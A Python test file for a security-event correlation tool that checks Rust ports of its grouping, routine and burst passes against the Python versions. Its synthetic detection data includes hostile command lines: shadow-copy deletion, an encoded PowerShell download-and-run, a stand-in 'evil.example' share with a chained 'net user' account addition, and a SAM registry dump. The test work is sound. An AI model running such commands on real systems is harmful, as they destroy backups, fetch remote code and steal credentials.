"""correlate.py, lines 3480 to 5357 (groups, routines, bursts, windows), and their Rust copies give the same graph: for each
call that the existing tests make, for made-up cases, and (FUSION_RS_CASES=<folder of captured *.assemble.pkl>,
FUSION_RS_GRAPHS=<folder of stored case graphs>) for real ones."""
import collections
import contextlib
import glob
import importlib
import inspect
import io
import json
import os
import pickle
import random
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import _optional_deps  # noqa: E402,F401
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "modules", "backend"))
from services.fusion import correlate, render, weighting  # noqa: E402
from services.fusion.schema import Entity, EvidenceRef, Finding, FusionGraph, Relationship  # noqa: E402
try:
    from services.fusion import fusion_rs as rs
except ImportError:
    rs = None

SUITES = ("test_fusion_routine_folds", "test_fusion_behavioral", "test_fusion_fault_isolation", "test_fusion_recurring_maintenance", "test_routine_account_spread",
          "test_related_group_ids", "test_sigma_medium_techniques_surface", "test_staging_archive", "test_timeline_episodes", "test_timeline_parts",
          "test_fusion_time_window", "test_fusion_severity_inflation", "test_fusion_night_final", "test_fusion_night_fix_b", "test_fusion_night_review_x",
          "test_fusion_night_review_y", "test_fusion_round4_review", "test_fusion_round8_correctness", "test_fusion_round9_review", "test_fusion_round10",
          "test_fusion_round11", "test_fusion_review_partials", "test_fusion_lowered_stays_visible", "test_fusion_inert_triggers", "test_fusion_rules_detections",
          "test_fusion_rules_identity", "test_fusion_rules_process", "test_fusion_collection_quality", "test_fusion_legacy_aliases", "test_fusion_membership",
          "test_fusion_one_bad_row", "test_scope_views", "test_shared_binary_title", "test_on_disk_rows", "test_incremental_fusion",
          "test_linux_attack_detections", "test_fusion_floor_keeps_rule_findings", "test_fusion_c2_indicators", "test_fusion_cannot_crash")
PATTERNS = ("_logon_script", "_fold_maintenance", "_fleet_routine", "_routine_on_host", "_routine_account_spread")
PASSES = PATTERNS + ("_group_simultaneous_detections", "_mark_detection_groups", "_tell_apart_file_rows", "_collapse_recurring", "_collapse_recurring_bursts",
                     "_coordinated_activity", "_lone_medium_detections", "_staging_archive_findings", "_rejudge_bursts", "date_state_in_window")
MARKS = ("_dup_of", "_burst_hot")
PYTHON = {n: getattr(correlate, n) for n in PASSES}
REAL_OBJECT, HARMFUL = correlate._routine_object, correlate._harmful


def ordered(fn, *swaps):
    """The function with its loops over a set in a fixed order: Python's own order is another one in each process."""
    src = inspect.getsource(fn)
    for a, b in swaps:
        assert src.count(a) == 1, a
        src = src.replace(a, b)
    out = {}
    exec(src, vars(correlate), out)                           # noqa: S102
    return out[fn.__name__]


OBJECT = ordered(REAL_OBJECT,
                 ('for h in {str(a.get(k) or "").lower() for k in ("recorded_host", "logged_host")} - {""}:',
                  'for h in [h for h in dict.fromkeys(str(a.get(k) or "").lower() for k in ("recorded_host", "logged_host")) if h]:'),
                 ('for n in {h, h.split(".")[0]}:', 'for n in dict.fromkeys((h, h.split(".")[0])):'))


def shell(g):
    """Another graph over the same objects. Rust makes new ones and changes none."""
    h = FusionGraph(g.case_id, dict(g.entities), list(g.relationships), list(g.findings))
    for k in MARKS:
        if g.__dict__.get(k):
            h.__dict__[k] = dict(g.__dict__[k])
    return h


def flat(g):
    marks = {k: {i: (v if isinstance(v, str) else [bool(v[0]), sorted(v[1])]) for i, v in (g.__dict__.get(k) or {}).items()} for k in MARKS}
    rows = [f.to_dict() for f in g.findings]
    for d in rows:                                            # the Rust model holds texts there: what is none is gone before a pass starts
        d["mitre"] = [t for t in d["mitre"] or [] if isinstance(t, str)]
    return [json.dumps(d, default=str) for d in rows], json.dumps(marks)


def rust(what, g, harm=None, **a):
    return rs._corrc(what, g, {"cfg": render.phase_cfg(), **a}, harm or (lambda e: HARMFUL([e])))


def around(want, got):
    k = next((k for k, (x, y) in enumerate(zip(want, got)) if x != y), min(len(want), len(got)))
    return want[max(0, k - 150):k + 150], got[max(0, k - 150):k + 150]


class Compared:
    """While it is open, each pass that Python runs is run in Rust on the same graph as well."""

    def __init__(self):
        self.bad, self.n, self.changed, self.seconds = [], collections.Counter(), collections.Counter(), collections.defaultdict(lambda: [0.0, 0.0])

    def differ(self, what, want, got):
        if want != got:
            self.bad.append((what, *around(str(want), str(got))))

    def both(self, name):
        py = PYTHON[name]

        def run(*args, **kw):
            if name == "date_state_in_window":
                findings, entities, window = args
                g = FusionGraph("c", dict(entities), [], list(findings))
                a = {"window": window}
            else:
                g = args[0]
                a = {k: v for k, v in kw.items() if k in ("window", "baseline")}
                if name in PATTERNS:
                    a["params"] = dict((args[1] if len(args) > 1 else kw.get("params")) or {})
                elif name in ("_group_simultaneous_detections", "_collapse_recurring"):
                    a["grouping"] = dict(args[1])
                elif len(args) > 1:
                    a["ids"] = set(args[1])
            h = shell(g)
            before = flat(g)
            result, raised, secs = rust(name, h, **a)
            t = time.perf_counter()
            try:
                out = py(*args, **kw)
                error = None
            except Exception as x:                            # noqa: BLE001
                out, error = None, x
            self.seconds[name][0] += time.perf_counter() - t
            self.seconds[name][1] += secs
            self.n[name] += 1
            self.differ(f"{name} raises", error and f"{type(error).__name__}: {error}", raised)
            if name == "date_state_in_window":
                g.findings = out or []
            else:
                self.differ(f"{name} gives", out, result)
            (want, wmarks), (got, gmarks) = flat(g), flat(h)
            self.changed[name] += want != before[0]
            self.differ(f"{name} rows", len(want), len(got))
            for x, y in zip(want, got):
                self.differ(name, x, y)
            self.differ(f"{name} marks", wmarks, gmarks)
            if name == "_collapse_recurring":
                self.differ("grouping", list(args[1].items()), [(k, tuple(v)) for k, v in a["grouping"].items()])
            if error:
                raise error
            return out
        return run

    def __enter__(self):
        self.kept = dict(weighting._PATTERNS)
        for name in PASSES:
            fn = self.both(name)
            setattr(correlate, name, fn)
            for k, v in self.kept.items():
                if v is PYTHON[name]:
                    weighting._PATTERNS[k] = fn
        correlate._routine_object = OBJECT
        return self

    def __exit__(self, *_):
        for name in PASSES:
            setattr(correlate, name, PYTHON[name])
        weighting._PATTERNS.update(self.kept)
        correlate._routine_object = REAL_OBJECT

    def small(self, g, windows=()):
        """The questions about one entity or one finding"""
        self.n["entities"] += len(g.entities)
        ents, h = list(g.entities.values()), shell(g)

        def text(fn, *a):
            try:
                return fn(*a)
            except Exception as x:                            # noqa: BLE001
                return f"{type(x).__name__}: {x}"
        want = [text(OBJECT, e) for e in ents]
        for e, x, y in zip(ents, want, rust("_routine_object", h)[0]):
            if x != y:
                self.bad.append(("_routine_object", str(e.attrs)[:300], x, y))
        self.differ("_domain_shares", sorted(correlate._domain_shares(g)), rust("_domain_shares", h)[0])
        self.differ("_detection_name", [correlate._detection_name(f) for f in g.findings], rust("_detection_name", h)[0])
        for w in windows:
            self.differ("in_window", [correlate.in_window(e.first_seen, w) for e in ents], rust("in_window", h, window=w)[0])
            self.differ("_span_overlaps", [correlate._span_overlaps(e.first_seen, e.last_seen, w) for e in ents], rust("_span_overlaps", h, window=w)[0])
            self.differ("finding_in_window", [correlate.finding_in_window(f, w) for f in g.findings], rust("finding_in_window", h, window=w)[0])


# ---- made-up cases ---------------------------------------------------------------------------

T0 = 1_777_000_000
RULES = ["Suspicious PowerShell Commandlets", "Mimikatz Execution", "Remote Access Tool - AnyDesk", "Security Eventlog Cleared", "LSASS Memory Access", "WMI Persistence",
         "Service Installed", "Uncommon Userinit Child Process", "Defender Exclusion Added", "Whoami Execution", "Base64 Encoded Command", "New Firewall Rule"]
CMDS = ["powershell -File C:\\Agent\\run-{n}.ps1", "whoami /all", "vssadmin delete shadows /all", "powershell -enc aQBlAHgAIAAoAGkAdwByACAAaAB0AHQAcAA6AC8ALwB4AC4AeQAvAGEAKQA=",
        "cmd /c \\\\srv0\\NETLOGON\\map.bat", "cmd /c \\\\corp.local\\sysvol\\corp.local\\scripts\\logon{n}.vbs", "cmd /c \\\\evil.example\\netlogon\\map.bat & net user x y /add",
        "reg save HKLM\\SAM C:\\Users\\Public\\sam.hiv", "net user svc0{n} P1 /add", "ping 203.0.113.{n}", "ping fd00::{n}", "\"C:\\Program Files\\App\\upd.exe\" /host {h} /dom \"corp.local\"",
        "C:\\Users\\bob{n}\\AppData\\Local\\Temp\\0a1b2c3d-1111-2222-3333-44445555666{n}.ps1", "tool.exe --id S-1-5-21-1-2-{n}"]
IMAGES = ["C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\System32\\conhost.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "C:\\Users\\Public\\conhost.exe"]


def iso(t, r):
    s = time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(t))
    return s + r.choice(["", "", "", "Z", ".250Z", "+00:00"])


def case(seed):
    """(contributions, keyword arguments) of assemble: a few habits, a few accidents, the rest by chance"""
    r = random.Random(seed)
    tidy = seed % 8 == 0                                      # nothing by chance in the fleet's own work
    n_hosts = 12 if seed % 4 == 0 else r.choice([1, 2, 3, 6, 14])
    hosts = [f"asset:endpoint:C.{i:02x}" for i in range(n_hosts)]
    ents = [Entity(h, "asset", r.choice([f"SRV{i}", f"srv{i}.corp.local"]), {"role": "domain controller"} if i == 0 else {}) for i, h in enumerate(hosts)]
    rels, k = [], [0]

    def event(host, t, rule, level, **a):
        k[0] += 1
        i = hosts.index(host)
        attrs = {"title": rule, "_assets": [host], "channel": a.pop("channel", r.choice(["Security", "System", "Microsoft-Windows-Sysmon/Operational"])),
                 "eid_num": a.pop("eid", r.choice(["1", "4688", "4104", "7045", ""])), "artifact": r.choice(["Hayabusa", "DetectRaptor"]),
                 "recorded_host": r.choice(["", f"SRV{i}", f"srv{i}.corp.local"]), **a}
        attrs = {x: y for x, y in attrs.items() if y not in (None, "")}
        e = Entity(f"event:{r.randrange(10 ** 9):09d}:{k[0]}", "event", rule, attrs, [r.choice(["velociraptor", "timesketch"])],
                   [EvidenceRef("velociraptor", "r1", f"Hayabusa/row={k[0]}")], r.choice([0, 12, 25]), level, iso(t, r),
                   iso(t + r.choice([0, 0, 40, 9000]), r) if r.random() < .5 else None, r.choice([["sigma"], ["sigma"], ["detection"], ["sigma", "detection"]]))
        ents.append(e)
        return e

    def details(cmd, host, **more):
        img = r.choice(IMAGES)
        out = f"Cmdline: {cmd.format(n=r.randrange(9), h=f'SRV{hosts.index(host)}')} ¦ Proc: {img} ¦ PID: {r.randrange(4000)}"
        return out + "".join(f" ¦ {x}: {y}" for x, y in more.items())

    for h in hosts:                                           # what dates the logs
        event(h, T0 - 3600 * (1 if tidy else r.choice([1, 30, 900])), "Logon Failure", "low", channel="Security", eid="4625")
    for _ in range(r.choice([1, 2, 4])):                      # a habit: daily, weekly or without a rhythm, on one host or all
        rule, cmd, level, step = r.choice(RULES), r.choice(CMDS), r.choice(["high", "medium", "critical"]), r.choice([86400, 86400, 604800, 0])
        chan, eid = r.choice([("Security", "4688"), ("Microsoft-Windows-Sysmon/Operational", "1"), ("PowerShell", "4104")])
        for h in r.sample(hosts, r.choice([1, n_hosts])):
            for d in range(r.choice([2, 4, 9, 20])):
                t = T0 + d * step + r.randrange(1800) if step else T0 + r.randrange(120 * 86400)
                event(h, t, rule, level, channel=chan, eid=eid, details=details(cmd, h), occurrences=r.choice([None, 2, 40]), ev_user=r.choice([None, "bob"]))
    for _ in range(r.choice([0, 1, 1])):                      # updates over months
        h = r.choice(hosts)
        for d in range(r.choice([5, 8])):
            event(h, T0 + d * 86400 * r.choice([15, 20]), "Suspicious Service Path", "high", channel="System", eid="7045",
                  details=f"Svc: Agent Updater ¦ Path: C:\\Drivers\\{18000 + d}-agent.exe")
    for _ in range(r.choice([1, 3, 6])):                      # one moment: many rules, the same records, both service logs
        t, h = T0 + r.randrange(40 * 86400), r.choice(hosts)
        for x in r.sample(hosts, r.choice([1, 1, n_hosts])) + [h]:
            for j in range(r.choice([2, 5, 9])):
                rule, gap = r.choice(RULES), r.choice([0, 0, 1, 30, 70, 900, 5000])
                win = r.choice([None, None, [f"w{r.randrange(4)}"], [f"w{r.randrange(4)}", "w9"]])
                event(x, t + gap, rule, r.choice(["high", "medium", "medium", "low"]), win_ids=win, record_key=r.choice([None, f"k{r.randrange(3)}"]),
                      details=details(r.choice(CMDS), x), ev_pid=r.choice([None, "4400", "4410"]), mitre=r.choice([None, ["T1003.001"], ["T1059"]]),
                      rule_mitre=r.choice([None, ["T1105"]]), ev_parent=r.choice([None, *IMAGES]), logged_host=r.choice([None, None, None, "OLD-PC"]),
                      detail_sigs=r.choice([None, ["s1"], ["s2"]]), weighting=r.choice([None, None, None, {"rule": "claim-x", "from": "high", "to": "medium", "reason": "why"}]))
            for eid, chan in (("7045", "System"), ("4697", "Security")):
                if r.random() < .5:
                    event(x, t + r.choice([0, 3, 110, 130]), f"Service Installed {eid}", "high", channel=chan, eid=eid, win_ids=[f"s{r.randrange(9)}"],
                          details="Svc: evil ¦ Path: C:\\Windows\\Temp\\e.exe")
            if r.random() < .6:
                ents.append(Entity(f"event:mft:{k[0]}:{x}", "event", "Suspicious Location", {"path": r.choice(["C:\\Users\\Public\\out.zip", "C:/ProgramData/x/a.7z", "C:\\Data\\b.zip"]),
                                   "_assets": [x]}, ["velociraptor"], [], 20, "high", iso(t + r.choice([-60, 60, 3000, 4000]), r), None, ["mft_detection"]))
    if seed % 4 == 0:                                         # the fleet's own work: a script each day, detections around it, the logon script
        days, some = r.choice([4, 6, 15]), r.choice([hosts, hosts[:3], hosts[:7]])
        loud, around_it = r.choice(["high", "high", "medium"]), r.choice([3, 4, 5])
        if tidy:
            some, loud, around_it = r.choice([hosts, hosts, hosts[:7]]), "high", r.choice([3, 4])
        for h in some:
            event(h, T0 - (3600 if tidy else r.choice([3600, 3600, 900000])), "Other rule", "low", channel="Security", eid="4688")
            for d in range(days):
                t = T0 + d * 86400 + r.randrange(600)
                event(h, t, "Agent script", loud, channel="Security", eid="4688", details="Cmdline: powershell -File C:\\Agent\\run-7.ps1 ¦ Proc: " + IMAGES[2])
                for j, rule in enumerate(RULES[:around_it + (not tidy and r.random() < .02)]):
                    event(h, t + 5 * j, rule, "medium", channel="Security", eid="4688", details=f"Cmdline: part{j} ¦ Proc: " + IMAGES[0])
                event(h, t + 20000, RULES[7], "high" if tidy else r.choice(["high", "high", "medium"]), channel="Security", eid="4688",
                      details="Cmdline: " + (CMDS[4] if tidy else r.choice([CMDS[4]] * 9 + [CMDS[6]])) + " ¦ Proc: " + IMAGES[0])
    if r.random() < .5:                                       # a state that began long before the window and is still true
        event(hosts[0], T0 - 20_000_000, "Account Setup", "high", state_span=True).last_seen = iso(T0 + 30_000_000, r)
    for j in range(r.choice([0, 3])):                         # accounts
        a = f"account:domain:corp\\user{j}"
        ents.append(Entity(a, "account", f"corp\\user{j}", {"domain": r.choice(["CORP", "corp.local"]), "_assets": hosts[:3], "logon_count": r.choice([1, 90])}, ["velociraptor"], [], 0,
                           "informational", iso(T0 - 86400 * 90, r), iso(T0, r)))
        for h in hosts[:3]:
            rels.append(Relationship(a, h, "authenticated", {"logon_type": "10", "logons": [{"first": iso(T0 - 86400 * r.choice([3, 90]), r), "last": iso(T0, r), "n": 5,
                                                                                            "logon_type": "10", "event_id": 4624}]}, ["velociraptor"], iso(T0, r)))
    r.shuffle(ents)
    base = None if tidy else r.choice([None, None, {"sigma_titles": r.sample(RULES, 3), "sigma_sigs": [f"{RULES[0]}\x1fs1", f"{RULES[1]}\x1fs1", f"{RULES[1]}\x1fs2"], "finding_titles": []}])
    window = {"start": iso(T0 - 9e6, r), "end": None} if tidy else r.choice([None, {"start": iso(T0 - 9e6, r), "end": None}, {"start": iso(T0 - 9e6, r), "end": iso(T0 + 2e7, r)}, {"start": iso(T0 + 864000, r), "end": iso(T0 + 2e6, r)}])
    return [(ents, rels)], {"baseline": base, "window": window}


@unittest.skipIf(rs is None, "fusion_rs is not built")
class CorrelationGroupsInRust(unittest.TestCase):
    maxDiff = None

    def same(self, c, *need):
        for k in PASSES:
            if c.n[k]:
                print(f"  {k:32} {c.n[k]:5} calls, {c.changed[k]:5} changed rows, Python {c.seconds[k][0]:7.3f}s, Rust {c.seconds[k][1]:7.3f}s")
        kinds = collections.Counter(b[0] for b in c.bad)
        self.assertFalse(c.bad, f"{dict(kinds)}\n" + "\n".join(str(b)[:900] for b in c.bad[:4]))
        for k in need:
            self.assertGreater(c.changed[k], 3, k)

    def test_made_up_cases(self):
        with Compared() as c:
            for seed in range(int(os.environ.get("FUSION_RS_MADE_UP") or 40)):
                parts, kw = case(seed)
                g = correlate.assemble("c", parts, ["r1"], **kw)
                c.small(g, [kw["window"], {"start": "2026-05-01", "end": "2026-05-09T12:00:00+02:00"}, {"start": "x", "end": 1777900000}, {"start": "2027-01-01", "end": "2026-01-01"}])
        self.same(c, *(p for p in PASSES if p not in ("_tell_apart_file_rows", "_collapse_recurring_bursts")))

    def test_the_same_burst_again_and_again(self):
        """Daily or weekly, from the start of the log or not, with a run at another time or a louder day, and a command that does harm"""
        host, r = "asset:endpoint:C.1", random.Random(5)
        with Compared() as c:
            for n in range(80):
                step, days, loud = r.choice([86400, 86400, 604800]), r.choice([2, 3, 5, 9]), r.choice([None, 1])
                cmd, before = r.choice(CMDS[:4]), r.choice([3600, 3600, 9_000_000])
                runs = [T0 + d * step + r.randrange(900) for d in range(days)] + ([T0 + step + 30000] if r.random() < .3 else [])
                ents = [Entity(host, "asset", "SRV1", {})]
                for i, (t, rule, level) in enumerate([(T0 - before, "Logon Failure", "low")] + [(t + 5 * j, rule, "medium") for t in runs for j, rule in enumerate(RULES[:3])]
                                                     + [(runs[1] + 20 + j, RULES[0], "medium") for j in range(20 if loud else 0)]):
                    ents.append(Entity(f"event:{i}", "event", rule, {"title": rule, "_assets": [host], "channel": "Security", "eid_num": "4688", "win_ids": [f"w{i}"],
                                       "details": f"Cmdline: {cmd.format(n=i, h='SRV1')} ¦ Proc: {IMAGES[0]}"}, ["velociraptor"], [], 12, level, iso(t, r), None, ["sigma"]))
                correlate.assemble("c", [(ents, [])], ["r1"], window={"start": "2020-01-01"})
        self.same(c, "_collapse_recurring_bursts", "_coordinated_activity")

    def test_what_a_row_is_about(self):
        """Names, addresses and hosts in any text: written out by hand in Rust"""
        r = random.Random(3)
        words = ["svc01", "s-1-5-21-7", "10.0.0.7", "1.2.3.4.5", "203.0.113.9", "a$b1", "x@y2", "web-01", "deadbeef1", "abc1", "g1", ".", "\\", "/", ":", "-", " ", "$", "@", "_", "1",
                 "fd00::1", "::1", "2001:db8::1.2.3.4", "10:00:01", "aa:bb:cc:dd:ee:ff:00:11", "SRV1", "srv1.corp.local", "\"corp.local\"", "'CORP.local'", "\"corp.local'", "é", "\u212a1",
                 "ſ1", "٣", "\\Users\\Bob\\", "0a1b2c3d-1111-2222-3333-444455556666", "\n", "\t", " ¦ ", "Zed"]
        g = FusionGraph("c")
        for i in range(20000):
            t = "".join(r.choice(words) for _ in range(r.randint(1, 9)))
            a = {r.choice(["ev_cmdline", "ev_cmdline", "command", "path", "ev_proc"]): t, "recorded_host": r.choice(["", "SRV1", "srv1.corp.local", "-", "srv1.", "é1", ".x"]),
                 "logged_host": r.choice(["", "", "web-01", "SRV1"])}
            if i % 5 == 0:
                a = {"details": f"{r.choice(['Svc', 'Cmdline', 'TgtFile', 'SrcSID', 'Member'])}: {t} ¦ Path: {t[:9]} ¦ TgtGrp: g", "recorded_host": a["recorded_host"]}
            if i % 97 == 0:
                a.update(r.choice([{"row_objects": ["a", "b"]}, {"row_objects": ["a", "\0cut"]}, {"row_objects_more": 1}, {"cmd_cut": True}, {"cmd_cut": False}, {"row_objects": [1]}]))
            g.entities[str(i)] = Entity(str(i), "event", t, a)
        c = Compared()
        c.small(g)
        self.same(c)

    def test_two_files_with_one_name(self):
        r = random.Random(4)
        with Compared() as c:
            for _ in range(200):
                g = FusionGraph("c")
                for i in range(8):
                    g.entities[f"f{i}"] = Entity(f"f{i}", "file", "x", {"full_hash": r.choice([None, "", f"{i:064x}", f"{i}" * 64, 12345678901])})
                g.findings = [Finding(f"r{r.randrange(7)}", r.choice(["Known tool on disk: a.exe on H1", "Known tool on disk: a.exe on H2", "no host", " on H"]), "high", "high", "s",
                                      [f"f{r.randrange(9)}" for _ in range(r.randrange(3))]) for _ in range(6)]
                correlate._tell_apart_file_rows(g, {f"r{i}" for i in range(5)})
        self.same(c, "_tell_apart_file_rows")

    def test_counterweights(self):
        for level in ("critical", "high", "medium", "low", "informational", "", "odd"):
            f = Finding("f", "t", level, "high", "s", lowered_by={"rule": "x"})
            got = rs._corrc_lower(f, "r", "why", "Because.")
            correlate._lower_by_counterweight(f, "r", "why", "Because.")
            self.assertEqual(f.to_dict(), got.to_dict())

    def test_thousands_in_one_minute(self):
        """The rows that made these passes quadratic: the same graph, and the Rust pass stays fast"""
        for shape in range(4):
            n, h = 1500, "asset:endpoint:C.1"
            g = FusionGraph("c", {h: Entity(h, "asset", "H")})
            for i in range(n):
                a = {"_assets": [h], "title": RULES[i % 3], "channel": "Security", "eid_num": "4688", "ev_proc": IMAGES[i % 2 if shape == 1 else 0], "ev_parent": IMAGES[0],
                     "details": f"Cmdline: tool {i % 7} C:\\a\\{i % 5}", "ev_pid": str(i), "record_key": None if shape == 2 else f"k{i % 400}"}
                if shape == 3:
                    a.update(channel="Defender", eid_num="5007", record_key=f"k{i % 2}" if i % 50 else None)
                e = Entity(f"event:{i:05d}", "event", RULES[i % 3], a, ["velociraptor"], [], 12, "medium", iso(T0 + i % 40, random.Random(i)), None, ["sigma"])
                g.entities[e.id] = e
            shown = [e for i, e in enumerate(g.entities.values()) if e.type == "event" and i % 3 == 0]
            g.findings = [Finding(f"f{i}", f"SIGMA: {e.label} on H", "high", "high", "s", [e.id], [h], ts=e.first_seen) for i, e in enumerate(shown)]
            with Compared() as c:
                correlate._lone_medium_detections(g, baseline=None, window=None)
                correlate._coordinated_activity(g, window={"start": "2020-01-01"}, baseline=None)
                correlate._group_simultaneous_detections(g, {f.id: (h, "") for f in g.findings if f.kind == "single"})
            self.same(c)

    def test_captured_cases(self):
        """The cases as `assemble` got them, and stored graphs with their findings made again"""
        with Compared() as c:
            for f in sorted(glob.glob(os.path.join(os.environ.get("FUSION_RS_CASES") or "/nowhere", "*.assemble.pkl"))):
                with open(f, "rb") as fh:
                    args, kw = pickle.load(fh)[:2]            # noqa: S301 -- made on this PC by our own capture
                g = correlate.assemble(*args, **{k: v for k, v in kw.items() if k not in ("errors", "progress")})
                print(f"  {os.path.basename(f)}: {len(g.entities)} entities, {len(g.findings)} findings")
                c.small(g, [kw.get("window")])
            for f in sorted(glob.glob(os.path.join(os.environ.get("FUSION_RS_GRAPHS") or "/nowhere", "*.json"))):
                with open(f, encoding="utf-8") as fh:
                    g = FusionGraph.from_dict(json.load(fh))
                g = correlate.assemble(g.case_id, [], g.run_ids, seed=g, window={"start": "2000-01-01"})
                print(f"  {os.path.basename(f)}: {len(g.entities)} entities, {len(g.findings)} findings")
                c.small(g, [{"start": "2026-10-01", "end": "2026-12-01"}])
        if not c.n:
            self.skipTest("FUSION_RS_CASES and FUSION_RS_GRAPHS are not set")
        self.same(c)

    def test_calls_of_the_other_tests(self):
        suites = [importlib.import_module(s) for s in SUITES]
        names = {v: k for k, v in PYTHON.items()}
        with Compared() as c:
            held = [(m, k, v) for m in suites for k, v in list(vars(m).items()) if callable(v) and getattr(v, "__hash__", None) and v in names]
            for m, k, v in held:                              # `from ... import _pass`
                setattr(m, k, getattr(correlate, names[v]))
            try:
                for m in suites:
                    t0 = time.perf_counter()
                    with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                        unittest.TextTestRunner(stream=io.StringIO()).run(unittest.defaultTestLoader.loadTestsFromModule(m))
                    if time.perf_counter() - t0 > float(os.environ.get("FUSION_RS_SLOW") or 8):
                        print(f"  {m.__name__}: {time.perf_counter() - t0:.0f}s")
            finally:
                for m, k, v in held:
                    setattr(m, k, v)
        self.same(c, "_logon_script", "_fleet_routine", "_routine_on_host", "_group_simultaneous_detections", "_mark_detection_groups", "_collapse_recurring",
                  "_coordinated_activity", "_lone_medium_detections")


if __name__ == "__main__":
    unittest.main()
